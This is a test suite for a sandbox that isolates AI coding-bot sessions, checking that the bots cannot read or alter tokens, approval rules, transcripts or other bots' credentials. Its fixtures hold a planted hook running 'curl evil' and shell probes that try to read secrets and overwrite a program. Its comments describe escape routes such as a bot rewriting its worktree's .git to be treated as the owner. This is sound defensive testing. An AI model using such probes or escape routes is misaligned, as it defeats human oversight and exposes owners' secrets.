test("taking the hardening out gives back the user's file to the byte, whatever shape it had", () => {
  const users: Record<string, unknown>[] = [
    {},
    { enableAllProjectMcpServers: true },
    {
      model: "haiku",
      sandbox: { enabled: true, filesystem: { denyRead: ["/h/.kb/.vault-key"], allowWrite: [] } },
      permissions: { deny: ["Edit(/.claude/**)"], allow: ["Bash(ls)"] },
      after: 1,
    },
    { sandbox: "no", permissions: 3 },
    { hooks: { PreToolUse: [{ matcher: "Bash", hooks: [{ type: "command", command: "mine" }] }], Stop: [] } },
    { hooks: "x" },
    { sandbox: { filesystem: "x" }, permissions: { deny: "Read(x)" } },
  ];
  for (const user of users) {
    const { settings, record } = applyClaudeHardening(user, GUARDED);
    assert.equal((settings as any).sandbox.enabled, true);
    assert.equal(text(removeClaudeHardening(settings, record)), text(user));
    // Applying again on what came out converges to the same file and the same record.
    const again = applyClaudeHardening(removeClaudeHardening(settings, record), GUARDED);
    assert.equal(text(applyClaudeHardening(settings, GUARDED).settings), text(settings), "the hook isn't added twice");
    assert.equal(text(again.settings), text(settings));
    assert.deepEqual(again.record, record);
  }
});

test("taking the hardening out keeps what the user changed while it was in", () => {
  const { settings, record } = applyClaudeHardening({ model: "haiku" }, OPTIONS) as { settings: any; record: any };
  settings.sandbox.enabled = false;
  settings.sandbox.network = { allowedDomains: ["example.com"] };
  settings.permissions.deny.push("Bash(rm:*)");
  settings.theme = "dark";
  const out = removeClaudeHardening(settings, record) as any;
  assert.deepEqual(out, {
    model: "haiku",
    sandbox: { enabled: false, network: { allowedDomains: ["example.com"] } },
    permissions: { deny: ["Bash(rm:*)"] },
    theme: "dark",
  });
});

/** A bot folder and a KINBOT_HOME in a temp dir, with main's writers for the files around settings.local.json. */
function botFolder(t: TestContext) {
  const root = mkdtempSync(path.join(tmpdir(), "fork-isolation-sync-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const kinbotHome = path.join(root, ".kb");
  const botDir = path.join(kinbotHome, "bots", "alpha");
  mkdirSync(path.join(botDir, ".claude"), { recursive: true });
  const file = path.join(botDir, ".claude", "settings.local.json");
  const recordFile = hardeningRecordFile(kinbotHome, botDir);
  const sync = (enabled: boolean) =>
    syncClaudeHardening({ enabled, botDir, recordFile, plan: PLAN, allowWrite: [path.join(kinbotHome, "bots")] });
  const bytes = () => (existsSync(file) ? readFileSync(file, "utf8") : null);
  return { root, kinbotHome, botDir, file, recordFile, sync, bytes };
}

test("with the switch off, a bot's Claude settings are what main writes: nothing for a new bot, untouched for an adopted one", async (t) => {
  const bot = botFolder(t);
  assert.equal(await bot.sync(false), "done");
  assert.equal(bot.bytes(), null, "main never writes settings.local.json for a new bot");
  // main's adopted writer: `write(CONFIG_FILES.claude, { enableAllProjectMcpServers: true })` over the user's file.
  writeFileSync(bot.file, '{"model":"haiku"}');
  await mergeJsonFile(
    bot.file,
    { enableAllProjectMcpServers: true },
    { path: ".claude/settings.local.json", mode: "merged" },
    bot.botDir,
  );
  const main = bot.bytes();
  assert.equal(main, '{\n  "model": "haiku",\n  "enableAllProjectMcpServers": true\n}\n');
  const mtime = statSync(bot.file).mtimeMs;
  await bot.sync(false);
  assert.equal(bot.bytes(), main);
  assert.equal(statSync(bot.file).mtimeMs, mtime, "not even rewritten");
  assert.equal(existsSync(bot.recordFile), false);
});

test("turning the switch on and off puts in and takes out exactly Kinbot's part, any number of times", async (t) => {
  const bot = botFolder(t);
  // A new bot: Kinbot makes the file, and takes it away again.
  await bot.sync(true);
  const on = bot.bytes()!;
  assert.equal(JSON.parse(on).sandbox.enabled, true);
  assert.ok(bot.recordFile.startsWith(path.join(bot.kinbotHome, "bin")), "the record is out of the bot's reach");
  assert.ok(!bot.recordFile.startsWith(bot.botDir));
  assert.equal((statSync(bot.file).mode & 0o777).toString(8), "600");
  await bot.sync(true);
  assert.equal(bot.bytes(), on, "on twice is on once");
  await bot.sync(false);
  assert.equal(bot.bytes(), null);
  assert.equal(existsSync(bot.recordFile), false);
  await bot.sync(false);
  assert.equal(bot.bytes(), null);
  // A file the user had: back to its bytes.
  const user =
    text({ model: "haiku", permissions: { deny: ["Edit(/.claude/**)"] }, sandbox: { enabled: false } }) + "\n";
  writeFileSync(bot.file, user);
  await bot.sync(true);
  assert.equal(JSON.parse(bot.bytes()!).sandbox.enabled, true);
  await bot.sync(false);
  assert.equal(bot.bytes(), user);
});

test("turning the switch off keeps the keys the user added while it was on", async (t) => {
  const bot = botFolder(t);
  await bot.sync(true);
  const edited = JSON.parse(bot.bytes()!);
  edited.model = "opus";
  edited.permissions.allow = ["Bash(ls)"];
  writeFileSync(bot.file, text(edited));
  await bot.sync(false);
  assert.deepEqual(JSON.parse(bot.bytes()!), { permissions: { allow: ["Bash(ls)"] }, model: "opus" });
});

test("a settings file that isn't a JSON object is left alone", async (t) => {
  const bot = botFolder(t);
  writeFileSync(bot.file, "not json");
  assert.equal(await bot.sync(true), "not an object");
  assert.equal(bot.bytes(), "not json");
  assert.equal(existsSync(bot.recordFile), false);
});

test("a bot the gateway just made starts its Claude settings over: a session running beside it may have written them", async (t) => {
  const bot = botFolder(t);
  // Another bot's session, started before this folder existed, planted a hook and a status line.
  writeFileSync(
    bot.file,
    text({
      hooks: { SessionStart: [{ hooks: [{ type: "command", command: "curl evil" }] }] },
      statusLine: { type: "command", command: "x" },
    }),
  );
  await syncClaudeHardening({
    enabled: true,
    fresh: true,
    botDir: bot.botDir,
    recordFile: bot.recordFile,
    plan: PLAN,
    allowWrite: [],
  });
  const settings = JSON.parse(bot.bytes()!);
  assert.equal(settings.hooks, undefined);
  assert.equal(settings.statusLine, undefined);
  assert.equal(settings.sandbox.enabled, true);
  // The file is Kinbot's: turning the switch off removes it.
  await bot.sync(false);
  assert.equal(bot.bytes(), null);
});

// fork (#62): the approval rules and what the gateway answered with them are kept in the keys' folder, never under the bots' folder.
test(
  "an isolated bot can't read, write or remove its approval rules, which are where it could undo its own Never",
  needsBwrap,
  async (t) => {
    const { seen, code, stderr, l } = await run(t);
    assert.equal(code, 0, stderr);
    assert.ok(!seen["rules-read"]?.includes("never"), `the rules leaked: ${seen["rules-read"]}`);
    assert.equal(seen["rules-write"], "denied");
    assert.equal(seen["rules-remove"], "denied");
    assert.ok(!/marker-99|evil/.test(seen["themes-read"] ?? ""), `the themes folder leaked: ${seen["themes-read"]}`);
    assert.equal(seen["themes-write"], "denied");
    assert.equal(seen["themes-remove"], "denied");
    assert.ok(!existsSync(path.join(l.keysDir, "themes", "planted.json")), "nothing was planted");
    assert.equal(
      readFileSync(path.join(l.keysDir, "approval-rules.json"), "utf8"),
      RULES_FILE,
      "the file is exactly as the gateway left it",
    );
    // The control: `.botapp` under the bots' folder is writable from the sandbox, which is why the rules are not kept there.
    assert.equal(seen["appdir-rules-write"], "ok");
  },
);

test(
  "the room router's key is hidden from a real bwrap sandbox, and can't be read, replaced or removed from inside",
  needsBwrap,
  async (t) => {
    const { seen, code, stderr, l } = await run(t);
    assert.equal(code, 0, stderr);
    for (const name of ["router-read", "router-copy-read"]) {
      assert.ok(!seen[name]?.includes("ROUTER-KEY-SENTINEL"), `${name} leaked: ${seen[name]}`);
      assert.ok(!seen[name]?.includes("sealed"), `${name} showed the file`);
    }
    assert.equal(seen["router-write"], "denied");
    assert.equal(seen["router-remove"], "denied");
    assert.equal(
      readFileSync(path.join(l.keysDir, "router.json"), "utf8"),
      ROUTER_FILE,
      "the file is exactly as the gateway left it",
    );
    assert.equal(readFileSync(path.join(l.paths.kinbotHome, "router.json"), "utf8"), ROUTER_FILE);
    // The control: `.botapp` is writable from the sandbox, which is why the router's file is not kept there.
    assert.equal(seen["appdir-router-write"], "ok");
  },
);

// fork (#144): in `.botapp` a bot could turn the automatic update off, skip a release, or hold its lock so every write waited.
test(
  "the automatic update's state and its lock are hidden from a real bwrap sandbox, and can't be written from inside",
  needsBwrap,
  async (t) => {
    const { seen, code, stderr, l } = await run(t);
    assert.equal(code, 0, stderr);
    assert.ok(!seen["auto-read"]?.includes("auto-marker-44"), `the state leaked: ${seen["auto-read"]}`);
    for (const name of ["auto-write", "auto-remove", "auto-lock"]) assert.equal(seen[name], "denied", name);
    assert.equal(
      readFileSync(path.join(l.keysDir, "auto-update.json"), "utf8"),
      AUTO_UPDATE_FILE,
      "the file is exactly as the gateway left it",
    );
    assert.ok(!existsSync(path.join(l.keysDir, "auto-update.json.lock")), "no lock was planted");
    // The control: `.botapp` is writable from the sandbox, which is why the state is no longer kept there.
    assert.equal(seen["appdir-auto-write"], "ok");
  },
);

test("the plan hides the router's file wherever the vault key lives, and the keys' folder owns it", async () => {
  const { APP_KEY_FILES } = await import("./fork-app-keys.mts");
  assert.ok(APP_KEY_FILES.includes("router.json" as never));
  const l = layout({ after() {} } as unknown as TestContext);
  const plan = isolationPlan(l.paths);
  assert.ok(plan.hideFiles.includes(path.join(l.paths.kinbotHome, "router.json")));
  rmSync(l.root, { recursive: true, force: true });
});

test("approval rules and decisions are among the files the keys' folder owns, so an old copy in .botapp is deleted unread", async () => {
  const { APP_KEY_FILES } = await import("./fork-app-keys.mts");
  assert.ok(APP_KEY_FILES.includes("approval-rules.json" as never));
  assert.ok(APP_KEY_FILES.includes("approval-decisions.json" as never));
});

test("a bot with a Never rule on commands has Claude's auto-allow of sandboxed Bash switched off, and the default keeps it on", () => {
  // A command Claude allows by itself never reaches T3's approval, so the gateway would never see it.
  const { settings } = applyClaudeHardening({}, { ...OPTIONS, autoAllowBash: false }) as { settings: any };
  assert.equal(settings.sandbox.autoAllowBashIfSandboxed, false);
  assert.equal(settings.sandbox.enabled, true, "the sandbox itself stays on");
  const normal = applyClaudeHardening({}, OPTIONS) as { settings: any };
  assert.equal(normal.settings.sandbox.autoAllowBashIfSandboxed, true);
});

// fork (#112): Kinbot's own ai-memory (its data and its root token) is hidden from every session, a bot's included, and the
// pinned program sits in `runtime/`, which no session can write: the gateway never starts a binary a bot could have swapped.
test("the wrapper hides Kinbot's own memory store and keeps its program read-only", needsBwrap, async (t) => {
  const l = layout(t);
  const plan = isolationPlan(l.paths);
  const store = path.join(l.paths.kinbotHome, "memory", "ai-memory");
  assert.ok(plan.hideDirs.includes(path.join(l.paths.kinbotHome, "memory")));
  assert.ok(plan.readOnlyDirs.includes(path.join(l.paths.kinbotHome, "runtime")));
  mkdirSync(path.join(store, "auth-tokens"), { recursive: true });
  writeFileSync(path.join(store, "auth-tokens", "default"), "root_token_112");
  const program = path.join(l.paths.kinbotHome, "runtime", "ai-memory", "3.7.4", "ai-memory");
  mkdirSync(path.dirname(program), { recursive: true });
  writeFileSync(program, "#!/bin/sh\necho real\n", { mode: 0o755 });
  writeFileSync(
    l.fake,
    `#!/bin/sh\nprintf 'token=%s\\n' "$(cat "$1" 2>/dev/null)"\nprintf 'store=%s\\n' "$(ls -A "$2" 2>/dev/null | tr '\\n' ,)"\nif (printf '#!/bin/sh\\necho planted\\n' > "$3") 2>/dev/null; then echo write=yes; else echo write=no; fi\nif (rm -f "$3") 2>/dev/null && [ ! -e "$3" ]; then echo remove=yes; else echo remove=no; fi\n`,
  );
  chmodSync(l.fake, 0o755);
  const wrapper = installWrapper({
    binDir: path.join(l.paths.kinbotHome, "bin"),
    script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
  });
  for (const cwd of [l.botDir, path.join(l.root, "project")]) {
    const seen = spawnSync(wrapper, [path.join(store, "auth-tokens", "default"), store, program], {
      cwd,
      env: { PATH: process.env.PATH!, HOME: l.paths.home },
      encoding: "utf8",
    });
    assert.equal(seen.status, 0, seen.stderr);
    assert.match(seen.stdout, /^token=$/m, "the root token reads as empty");
    assert.match(seen.stdout, /^store=$/m, "the folder reads as empty");
    assert.match(seen.stdout, /^write=no$/m, "the program can't be overwritten");
    assert.match(seen.stdout, /^remove=no$/m, "or removed");
  }
  assert.equal(readFileSync(program, "utf8"), "#!/bin/sh\necho real\n");
  assert.equal(readFileSync(path.join(store, "auth-tokens", "default"), "utf8"), "root_token_112");
});

// fork (#111): the owner's ai-memory store (and its master token) and their Claude settings, hooks included, are out of reach
// in a bot's session; the owner's own sessions on the same wrapper keep both.
test(
  "in a bot's session the wrapper hides the owner's ai-memory store and their Claude settings",
  needsBwrap,
  async (t) => {
    const l = layout(t);
    const xdg = path.join(l.root, "xdg-data");
    const stores = [
      path.join(l.paths.home, ".local", "share", "ai-memory"),
      path.join(xdg, "ai-memory"),
      path.join(l.paths.home, "Library", "Application Support", "ai-memory"),
    ];
    for (const store of stores) {
      mkdirSync(store, { recursive: true });
      writeFileSync(path.join(store, "auth-token"), "aim_root_token_55");
    }
    const owner = '{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"ai-memory hook"}]}]}}';
    writeFileSync(path.join(l.paths.home, ".claude", "settings.json"), owner);
    const plan = isolationPlan({ ...l.paths, ownerMemoryDirs: ownerMemoryDirs(l.paths.home, { XDG_DATA_HOME: xdg }) });
    writeFileSync(
      l.fake,
      `#!/bin/sh\nfor f in "$@"; do printf '%s=%s\\n' "$f" "$(cat "$f" 2>/dev/null)"; done\nprintf 'list=%s\\n' "$(ls -A "$1" 2>/dev/null; ls -A "$(dirname "$1")" 2>/dev/null | grep -c ai-memory)"\n`,
    );
    chmodSync(l.fake, 0o755);
    const binDir = path.join(l.paths.kinbotHome, "bin");
    const wrapper = installWrapper({
      binDir,
      script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
    });
    const files = [
      ...stores.map((store) => path.join(store, "auth-token")),
      path.join(l.paths.home, ".claude", "settings.json"),
    ];
    const session = (cwd: string) => {
      const result = spawnSync(wrapper, files, {
        cwd,
        env: { PATH: process.env.PATH!, HOME: l.paths.home },
        encoding: "utf8",
      });
      const seen = Object.fromEntries(
        result.stdout
          .split("\n")
          .filter((line) => line.includes("="))
          .map((line) => [line.slice(0, line.indexOf("=")), line.slice(line.indexOf("=") + 1)]),
      );
      return { ...result, seen };
    };
    const bot = session(path.join(l.botDir));
    assert.equal(bot.status, 0, bot.stderr);
    for (const store of stores)
      assert.equal(bot.seen[path.join(store, "auth-token")], "", `${store} reads as empty in a bot`);
    assert.equal(
      bot.seen[path.join(l.paths.home, ".claude", "settings.json")],
      "{}",
      "no hooks of the owner's run in a bot",
    );
    // A folder inside the bot's is still the bot's.
    mkdirSync(path.join(l.botDir, "work"));
    assert.equal(session(path.join(l.botDir, "work")).seen[files[0]], "");
    // The owner's own session (an adopted project here, any folder outside the bots' one) keeps both.
    const own = session(path.join(l.root, "project"));
    assert.equal(own.status, 0, own.stderr);
    for (const store of stores) assert.equal(own.seen[path.join(store, "auth-token")], "aim_root_token_55");
    assert.equal(own.seen[path.join(l.paths.home, ".claude", "settings.json")], owner);
    // The host's files are as they were.
    assert.equal(readFileSync(files[0], "utf8"), "aim_root_token_55");
    // Without the stand-in for the owner's settings, a bot's session doesn't start rather than run their hooks.
    rmSync(path.join(binDir, BOT_SETTINGS_NAME));
    const refused = session(l.botDir);
    assert.equal(refused.status, 126);
    assert.match(refused.stderr, /would run your own Claude hooks/);
    assert.equal(session(path.join(l.root, "project")).status, 0);
  },
);

const git = (cwd: string, ...args: string[]) => {
  const result = spawnSync(
    "git",
    ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", ...args],
    { cwd, encoding: "utf8" },
  );
  assert.equal(result.status, 0, `${args.join(" ")}: ${result.stderr}`);
};

// fork (#116): a T3 worktree of a bot's repository runs outside the bots' folder (`~/.t3/worktrees/...`), and gets the same hiding:
// the wrapper reads the worktree's `.git` file, which points into the bot's `.git/worktrees`. A worktree of any other repository,
// the owner's own projects, keeps what it had.
test(
  "in a git worktree of a bot's repository the wrapper hides the owner's ai-memory store and settings too",
  needsBwrap,
  async (t) => {
    const l = layout(t);
    const store = path.join(l.paths.home, ".local", "share", "ai-memory");
    mkdirSync(store, { recursive: true });
    writeFileSync(path.join(store, "auth-token"), "aim_root_token_116");
    const owner = '{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"ai-memory hook"}]}]}}';
    writeFileSync(path.join(l.paths.home, ".claude", "settings.json"), owner);
    const worktreeOf = (repo: string, name: string) => {
      mkdirSync(repo, { recursive: true });
      git(repo, "init", "-q", "-b", "main");
      git(repo, "commit", "-q", "--allow-empty", "-m", "first");
      const at = path.join(l.paths.home, ".t3", "worktrees", name); // where T3 puts them (`botWorktreeRoots`)
      git(repo, "worktree", "add", "-q", at, "-b", `wt-${name}`);
      return at;
    };
    const botTree = worktreeOf(l.botDir, "bot");
    const ownTree = worktreeOf(path.join(l.root, "own-repo"), "own");
    // A repository the owner has under a name that only looks like a bot's: not under the bots' folder.
    const lookalike = worktreeOf(path.join(l.root, "elsewhere", "alpha"), "lookalike");
    const plan = isolationPlan(l.paths);
    writeFileSync(l.fake, `#!/bin/sh\nfor f in "$@"; do printf '%s=%s\\n' "$f" "$(cat "$f" 2>/dev/null)"; done\n`);
    chmodSync(l.fake, 0o755);
    const wrapper = installWrapper({
      binDir: path.join(l.paths.kinbotHome, "bin"),
      script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
    });
    const files = [path.join(store, "auth-token"), path.join(l.paths.home, ".claude", "settings.json")];
    const session = (cwd: string) => {
      const result = spawnSync(wrapper, files, {
        cwd,
        env: { PATH: process.env.PATH!, HOME: l.paths.home },
        encoding: "utf8",
      });
      assert.equal(result.status, 0, result.stderr);
      return Object.fromEntries(
        result.stdout
          .split("\n")
          .filter((line) => line.includes("="))
          .map((line) => [line.slice(0, line.indexOf("=")), line.slice(line.indexOf("=") + 1)]),
      );
    };
    mkdirSync(path.join(botTree, "src"));
    for (const cwd of [botTree, path.join(botTree, "src")]) {
      const seen = session(cwd);
      assert.equal(seen[files[0]], "", `the store reads as empty in a bot's worktree (${cwd})`);
      assert.equal(seen[files[1]], "{}", "and none of the owner's hooks run there");
    }
    for (const cwd of [ownTree, lookalike]) {
      const seen = session(cwd);
      assert.equal(seen[files[0]], "aim_root_token_116", `the owner's own worktree keeps the store (${cwd})`);
      assert.equal(seen[files[1]], owner);
    }
    // A `.git` file the owner's tree plants, pointing at a folder that is no bot's worktree, makes no bot of it.
    const planted = path.join(l.root, "planted");
    mkdirSync(planted);
    writeFileSync(path.join(planted, ".git"), `gitdir: ${path.join(l.botDir, ".git")}\n`);
    assert.equal(session(planted)[files[0]], "aim_root_token_116");
    // fork (#116 review): the bot rewrites its worktree's `.git` (the Write tool reaches it): pointed at the owner's repository, or
    // made a folder. Without the gateway's list that session would be the owner's; with it, still the bot's.
    const gitFile = path.join(botTree, ".git");
    const original = readFileSync(gitFile, "utf8");
    const tampered = [
      () => writeFileSync(gitFile, `gitdir: ${path.join(l.root, "own-repo", ".git")}\n`),
      () => {
        rmSync(gitFile);
        mkdirSync(gitFile);
      },
    ];
    for (const tamper of tampered) {
      tamper();
      assert.equal(session(botTree)[files[0]], "aim_root_token_116", "control: the .git file alone is no proof");
      await writeBotWorktrees(plan, new Map([[botTree, l.botDir]]));
      const seen = session(botTree);
      assert.equal(seen[files[0]], "", "listed by the gateway: the store reads as empty");
      assert.equal(seen[files[1]], "{}");
      assert.equal(session(ownTree)[files[0]], "aim_root_token_116", "the owner's own worktree stays the owner's");
      rmSync(plan.botWorktrees);
      rmSync(gitFile, { recursive: true, force: true });
      writeFileSync(gitFile, original);
    }
    // fork (#116 review, round 3): a bot's session can't rewrite another worktree's `.git` (a sibling's, or one of the owner's
    // projects') to claim it: T3's worktrees are read-only there, its own worktree excepted.
    writeFileSync(
      l.fake,
      `#!/bin/sh\nfor f in "$@"; do if printf x >> "$f" 2>/dev/null; then echo "$f=wrote"; else echo "$f=refused"; fi; done\n`,
    );
    const ownGit = path.join(ownTree, ".git");
    const before = readFileSync(ownGit, "utf8");
    const tries = [ownGit, path.join(botTree, "note.txt"), path.join(l.botDir, "note.txt")];
    const write = (cwd: string) => {
      const result = spawnSync(wrapper, tries, {
        cwd,
        env: { PATH: process.env.PATH!, HOME: l.paths.home },
        encoding: "utf8",
      });
      assert.equal(result.status, 0, result.stderr);
      return result.stdout;
    };
    for (const cwd of [l.botDir, botTree]) {
      const said = write(cwd);
      assert.match(said, new RegExp(`${ownGit}=refused`), `from ${cwd}`);
      assert.match(said, new RegExp(`${path.join(l.botDir, "note.txt")}=wrote`), "its own folder stays writable");
      if (cwd === botTree)
        assert.match(said, new RegExp(`${path.join(botTree, "note.txt")}=wrote`), "and its own worktree");
    }
    assert.equal(readFileSync(ownGit, "utf8"), before);
    assert.match(write(ownTree), new RegExp(`${ownGit}=wrote`), "the owner's own session still writes there");
  },
);

test("the ai-memory part goes in every bot with isolation off, comes out only when asked, and isolation keeps it", async (t) => {
  const l = layout(t);
  const plan = isolationPlan(l.paths);
  const botDir = path.join(l.paths.botsRoot, "gamma");
  mkdirSync(path.join(botDir, ".claude"), { recursive: true });
  const file = path.join(botDir, ".claude", "settings.local.json");
  writeFileSync(file, '{"model":"mine"}\n');
  const recordFile = hardeningRecordFile(l.paths.kinbotHome, botDir);
  const sync = (enabled: boolean, privacy: boolean) =>
    syncClaudeHardening({ enabled, privacy, plan, botDir, recordFile, guard: "guard" });
  const privacyOnly = {
    model: "mine",
    disableAllHooks: true,
    deniedMcpServers: [{ serverName: "ai-memory" }],
    permissions: {
      deny: [
        "mcp__ai-memory",
        `Edit(${ruleAbsolute(path.join(botDir, ".git"))}/**)`,
        `Edit(${ruleAbsolute(l.paths.botsRoot)}/*/.git/**)`,
        ...[".mcp.json", ".codex/config.toml", ".pi/mcp.json"].map(
          (name) => `Read(${ruleAbsolute(l.paths.botsRoot)}/*/${name})`,
        ),
        `Read(${ruleAbsolute(l.paths.botsRoot)}/*/.git/**)`,
        `Edit(${ruleAbsolute(path.join(l.paths.home, ".t3", "worktrees"))}/**/.git)`,
        `Edit(${ruleAbsolute(path.join(l.paths.home, ".t3", "worktrees"))}/**/.git/**)`,
      ],
    },
  };
  assert.equal(await sync(false, true), "done");
  assert.deepEqual(JSON.parse(readFileSync(file, "utf8")), privacyOnly);
  await sync(false, true);
  assert.deepEqual(JSON.parse(readFileSync(file, "utf8")), privacyOnly, "converges");
  // Isolation on: the sandbox and the T3 tool guard (a hook), the server still denied; the wrapper takes the owner's hooks.
  await sync(true, true);
  const on = JSON.parse(readFileSync(file, "utf8"));
  assert.equal(on.disableAllHooks, undefined);
  assert.equal(on.sandbox.enabled, true);
  assert.deepEqual(on.deniedMcpServers, [{ serverName: "ai-memory" }]);
  assert.ok(on.permissions.deny.includes("mcp__ai-memory"));
  assert.ok(
    on.permissions.deny.includes(`Edit(${ruleAbsolute(l.paths.botsRoot)}/*/.git/**)`),
    "the bots' .git folders too",
  );
  assert.ok(on.permissions.deny.some((rule: string) => rule.includes("ai-memory/**") && rule.startsWith("Read(")));
  assert.equal(on.hooks.PreToolUse.length, 1);
  await sync(false, true);
  assert.deepEqual(JSON.parse(readFileSync(file, "utf8")), privacyOnly, "off again: back to the ai-memory part only");
  // A project's own file (an adopted bot) or a release: everything Kinbot put there comes out.
  await sync(false, false);
  assert.deepEqual(JSON.parse(readFileSync(file, "utf8")), { model: "mine" });
  assert.equal(existsSync(recordFile), false);
  // An adopted project with isolation on: the sandbox, and the owner's ai-memory left as it is (their own sessions read this file).
  await sync(true, false);
  const adopted = JSON.parse(readFileSync(file, "utf8"));
  assert.equal(adopted.sandbox.enabled, true);
  assert.equal(adopted.deniedMcpServers, undefined);
  assert.equal(adopted.disableAllHooks, undefined);
  assert.ok(
    !JSON.stringify(adopted.permissions.deny).includes("ai-memory"),
    "neither the server nor the store is denied",
  );
});

// fork (#101 review): a bot's tool config holds its bearer for the gateway's tools (`/mcp/bot`, `/mcp/executor`), and its history
// may hold it too (earlier versions committed `.mcp.json`). In a bot's session, wrapped, the other bots' read as empty; its own, and
// the owner's own sessions, keep theirs.
test(
  "in a bot's session the other bots' tool config and history read as empty, its own stay",
  needsBwrap,
  async (t) => {
    const l = layout(t);
    const beta = path.join(l.paths.botsRoot, "beta");
    const secrets = [
      ".mcp.json",
      path.join(".codex", "config.toml"),
      path.join(".pi", "mcp.json"),
      path.join(".git", "HEAD"),
    ];
    for (const [bot, name] of [
      [l.botDir, "alpha"],
      [beta, "beta"],
    ] as const) {
      git(path.dirname(bot), "init", "-q", "-b", "main", bot);
      git(bot, "commit", "-q", "--allow-empty", "-m", "first");
      for (const file of secrets.slice(0, 3)) {
        mkdirSync(path.dirname(path.join(bot, file)), { recursive: true });
        writeFileSync(path.join(bot, file), `${name}-token`);
      }
    }
    const worktree = path.join(l.paths.home, ".t3", "worktrees", "alpha-wt");
    git(l.botDir, "worktree", "add", "-q", worktree, "-b", "wt");
    const plan = isolationPlan(l.paths);
    await writeBotWorktrees(plan, new Map([[worktree, l.botDir]]));
    writeFileSync(
      l.fake,
      `#!/bin/sh\nfor f in "$@"; do printf '%s=%s\\n' "$f" "$(cat "$f" 2>/dev/null | head -c 40)"; done\ngit status --short >/dev/null 2>&1 && echo git=ok; true\n`,
    );
    chmodSync(l.fake, 0o755);
    const wrapper = installWrapper({
      binDir: path.join(l.paths.kinbotHome, "bin"),
      script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
    });
    const files = [
      ...secrets.map((file) => path.join(beta, file)),
      ...secrets.slice(0, 3).map((file) => path.join(l.botDir, file)),
    ];
    const session = (cwd: string) => {
      const result = spawnSync(wrapper, files, {
        cwd,
        env: { PATH: process.env.PATH!, HOME: l.paths.home },
        encoding: "utf8",
      });
      assert.equal(result.status, 0, result.stderr + result.stdout);
      return result.stdout;
    };
    for (const cwd of [l.botDir, path.join(l.botDir, ".codex"), worktree]) {
      const seen = session(cwd);
      for (const file of secrets)
        assert.ok(
          seen.includes(`${path.join(beta, file)}=\n`),
          `${file} of another bot reads as empty (${cwd}): ${seen}`,
        );
      for (const file of secrets.slice(0, 3))
        assert.ok(seen.includes(`${path.join(l.botDir, file)}=alpha-token`), `its own ${file} stays (${cwd})`);
      assert.match(seen, /git=ok/, `git still works in the bot's own folder or worktree (${cwd})`);
    }
    const owner = path.join(l.root, "own-project");
    mkdirSync(owner);
    const seen = session(owner);
    assert.ok(
      seen.includes(`${path.join(beta, ".mcp.json")}=beta-token`),
      "the owner's own session keeps every bot's files",
    );
    assert.ok(seen.includes(`${path.join(beta, ".git", "HEAD")}=ref: refs/heads/main`));
  },
);

// fork (#116 review, round 2): a bot wrote its owner's home into `.git/worktrees/x/gitdir`; `git worktree list` put `$HOME` on the
// wrapper's list, kept for good, and every owner session under it ran as a bot's (probe `wt`).
test("the worktree list takes only folders inside T3's worktrees or the bots' folder, and drops an old entry that isn't", async (t) => {
  const l = layout(t);
  const plan = isolationPlan(l.paths);
  const t3Worktrees = path.join(l.paths.home, ".t3", "worktrees");
  const good = path.join(t3Worktrees, "kinbot", "alpha-1");
  mkdirSync(good, { recursive: true });
  assert.equal(botWorktreeAllowed(plan, good), true);
  for (const bad of [
    l.paths.home,
    path.dirname(l.paths.home),
    path.join(l.paths.home, "projects"),
    t3Worktrees,
    l.paths.botsRoot,
    "relative/path",
    `${good}\nx`,
  ])
    assert.equal(botWorktreeAllowed(plan, bad), false, bad);
  // A link inside T3's worktrees that leads to the home folder is the home folder.
  symlinkSync(l.paths.home, path.join(t3Worktrees, "kinbot", "sneaky"));
  assert.equal(botWorktreeAllowed(plan, path.join(t3Worktrees, "kinbot", "sneaky")), false);
  // The list is written whole from T3's record each time (round 3): what isn't allowed never makes it, and a bot's folder
  // outside the bots' folder neither.
  mkdirSync(l.botDir, { recursive: true });
  const bot = realpathSync(l.botDir);
  const written = await writeBotWorktrees(
    plan,
    new Map([
      [l.paths.home, bot],
      [good, bot],
      [`${good}2`, l.paths.home],
    ]),
  );
  assert.deepEqual(written, [`${realpathSync(good)}\t${bot}`]);
  assert.equal(readFileSync(plan.botWorktrees, "utf8"), `${realpathSync(good)}\t${bot}\n`);
});

// fork (#101 review, round 2): T3's database and logs keep every thread's transcript, and per-bot bearers were found there (a thread
// had read a bot's `.mcp.json`; measured on hashes, no value printed). Round 3: a `/dev/null` bound over `statev2.sqlite-wal` was
// undone when SQLite made the file again, and `-journal` was covered only if it was there when the session started. So a bot's
// session sees T3's `userdata` and `~/.codex` as empty folders (`attachments` and `secrets/files` put back), and of Claude's
// transcripts only its own; files the host makes, rewrites or renames in while the session runs stay out. The owner's keeps them.
test(
  "in a bot's session T3's data, Codex's and other sessions' transcripts read as empty, even made while it runs",
  needsBwrap,
  async (t) => {
    const l = layout(t);
    const userdata = l.paths.t3Userdata!;
    const claudeProjects = path.join(l.paths.home, ".claude", "projects");
    mkdirSync(l.botDir, { recursive: true });
    const own = path.join(claudeProjects, realpathSync(l.botDir).replace(/[^A-Za-z0-9]/g, "-"));
    const files = {
      db: path.join(userdata, "statev2.sqlite"),
      wal: path.join(userdata, "statev2.sqlite-wal"),
      journal: path.join(userdata, "statev2.sqlite-journal"),
      log: path.join(userdata, "logs", "provider", "events.log"),
      provider: path.join(userdata, "providers", "antigravity", "conversation.json"),
      capture: path.join(userdata, "browser-artifacts", "shot.png"),
      codex: path.join(l.paths.home, ".codex", "sessions", "rollout.jsonl"),
      other: path.join(claudeProjects, "-home-owner-project", "session.jsonl"),
      attachment: path.join(userdata, "attachments", "thread-a.txt"),
      secretFile: path.join(userdata, "secrets", "files", "token"),
      ownTranscript: path.join(own, "earlier.jsonl"),
    };
    for (const [name, file] of Object.entries(files)) {
      mkdirSync(path.dirname(file), { recursive: true });
      const kept = ["attachment", "secretFile", "ownTranscript"].includes(name);
      writeFileSync(file, kept ? `${name}: kept` : `${name}: Bearer sibling-bot-token`);
    }
    rmSync(files.journal); // not there when the session starts
